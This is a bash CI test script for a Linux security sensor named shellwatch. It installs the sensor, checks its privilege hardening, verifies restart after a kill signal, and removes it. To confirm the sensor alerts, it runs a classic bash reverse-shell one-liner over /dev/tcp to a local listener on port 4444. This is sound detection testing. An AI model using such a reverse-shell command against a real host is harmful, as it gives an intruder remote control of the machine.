#!/bin/bash
# @file check.sh
# @brief Installs the service on this machine, attacks it a little, checks what it says and removes it.
# @author Santiago Caicedo
#
# It loads the sensor into the running kernel and writes to /usr/bin and /etc.
# It is meant for a machine that is thrown away afterwards, as a CI runner is.
set -euo pipefail

if [ "${CI:-}" != true ]; then
  echo "check.sh changes the machine it runs on; it runs only in CI" >&2
  exit 1
fi

root=$(cd "$(dirname "$0")/../.." && pwd)
unit=shellwatch.service

# fail prints a message and what the service said, and ends the test.
fail() {
  echo "FAIL: $*" >&2
  systemctl status --no-pager --full "${unit}" >&2 || true
  journalctl --no-pager -u "${unit}" -n 50 >&2 || true
  exit 1
}

# main_pid prints the pid of the sensor.
main_pid() {
  systemctl show "${unit}" -p MainPID --value
}

# remove takes everything away again.
remove() {
  systemctl stop "${unit}" 2> /dev/null || true
  rm -f /etc/systemd/system/shellwatch.service /usr/bin/shellwatch
  rm -rf /etc/shellwatch
  systemctl daemon-reload
}
trap remove EXIT

install -m 0755 "${root}/bin/shellwatch" /usr/bin/shellwatch
install -D -m 0644 "${root}/examples/exceptions.yaml" /etc/shellwatch/exceptions.yaml
install -m 0644 "${root}/packaging/systemd/shellwatch.service" /etc/systemd/system/shellwatch.service
systemctl daemon-reload

echo "== the unit"
systemd-analyze verify "/etc/systemd/system/${unit}"
# In tenths: 1.5 of 10, where 10 is a service with no protection at all.
systemd-analyze security --no-pager --threshold=15 "${unit}" | tail -1

echo "== the start"
systemctl start "${unit}" || fail "it does not start"
pid=$(main_pid)
[ "$(stat -c %u "/proc/${pid}")" -ne 0 ] || fail "it runs as root"
for status in /proc/"${pid}"/task/*/status; do
  grep -q '^CapPrm:[[:space:]]*0000000000000000$' "${status}" || fail "a thread kept capabilities: $(grep CapPrm "${status}")"
  grep -q '^NoNewPrivs:[[:space:]]*1$' "${status}" || fail "a thread can get new privileges"
  grep -q '^Seccomp:[[:space:]]*2$' "${status}" || fail "a thread has no filter of system calls"
done
echo "user $(stat -c %u "/proc/${pid}"), no capabilities in $(find "/proc/${pid}/task" -mindepth 1 -maxdepth 1 | wc -l) threads"

echo "== an alert"
python3 - << 'PY' &
import socket, time
listener = socket.socket()
listener.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
listener.bind(("127.0.0.1", 4444))
listener.listen(1)
connection, _ = listener.accept()
time.sleep(1)
connection.sendall(b"exit\n")
time.sleep(1)
PY
sleep 1
bash -c 'exec bash -i >& /dev/tcp/127.0.0.1/4444 0>&1' || true
wait
alert=""
for _ in $(seq 20); do
  alert=$(journalctl -u "${unit}" -o cat --no-pager | grep '^{' |
    jq -c 'select(.rule.id == "R1" and .destination.port == 4444)' | head -1)
  [ -n "${alert}" ] && break
  sleep 0.5
done
[ -n "${alert}" ] || fail "there is no alert about the reverse shell"
jq '{rule, process: {pid: .process.pid, executable: .process.executable, command_line: .process.command_line}, destination}' <<< "${alert}"

echo "== a signal does not get rid of it"
kill -TERM "${pid}"
for _ in $(seq 40); do
  now=$(main_pid)
  [ "${now}" != 0 ] && [ "${now}" != "${pid}" ] && systemctl is-active --quiet "${unit}" && break
  sleep 0.5
done
[ "${now}" != 0 ] && [ "${now}" != "${pid}" ] || fail "it did not start again"

echo "== the end"
systemctl stop "${unit}"
[ "$(systemctl show "${unit}" -p Result --value)" = success ] || fail "it did not end well"
echo "ok"
